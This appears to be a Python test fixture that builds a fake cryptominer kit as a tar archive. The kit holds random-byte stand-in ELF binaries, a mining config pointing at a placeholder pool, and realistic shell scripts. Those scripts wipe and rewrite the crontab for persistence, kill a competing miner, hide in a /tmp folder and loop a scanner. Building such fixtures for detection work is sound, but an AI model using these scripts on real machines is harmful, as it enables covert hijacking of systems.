"""A made-up kit in the shape of the real one: folders a, b, c, scripts and dummy programs. Harmless bytes."""
import io
import random
import struct
import tarfile

def elf(size, seed):
    r = random.Random(seed)
    head = b'\x7fELF\x02\x01\x01' + bytes(9) + struct.pack('<HHI', 2, 62, 1) + bytes(40)
    return head + r.randbytes(size - len(head))


def kit(big=2_000_000):
    files = {
      'initall': b'#!/bin/bash\ncd ~\ncd /tmp/.X291-unix/.rsync || exit\nchmod 777 *\n./init &\nsleep 1\n./c/go >/dev/null 2>&1 &\ncrontab -r\n(crontab -l; echo "11 */2 * * 0 /tmp/.X291-unix/.rsync/a/upd>/dev/null 2>&1") | crontab -\necho started\n',
      'init': b'#!/bin/bash\npkill -9 kdevtmpfsi\nrm -rf /tmp/.x\n./a/run\n',
      'a/run': b'#!/bin/bash\ncd "$(dirname "$0")"\nnohup ./kswapd0 >/dev/null 2>&1 &\n',
      'a/upd': b'#!/bin/sh\ncd /tmp/.X291-unix/.rsync/a\n./run\n',
      'a/config.json': b'{"pools":[{"url": "pool.test.example:3333","user":"48' + b'A' * 93 + b'"}]}',
      'a/kswapd0': elf(big, 1),
      'c/go': b'#!/bin/bash\nwhile true; do\n timeout 9h ./c/kthreadadd -t 505 -f 1 -s 12 -S 10 -p 0 -d 1 p ip\n sleep 3600\ndone\n',
      'c/kthreadadd': elf(900_000, 2)}
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode='w:gz', compresslevel=1) as t:
        for d in ('.rsync', '.rsync/a', '.rsync/c'):
            i = tarfile.TarInfo(d)
            i.type, i.mode = tarfile.DIRTYPE, 0o755
            t.addfile(i)
        for n, b in files.items():
            i = tarfile.TarInfo('.rsync/' + n)
            i.size, i.mode = len(b), 0o755
            t.addfile(i, io.BytesIO(b))
    return out.getvalue()
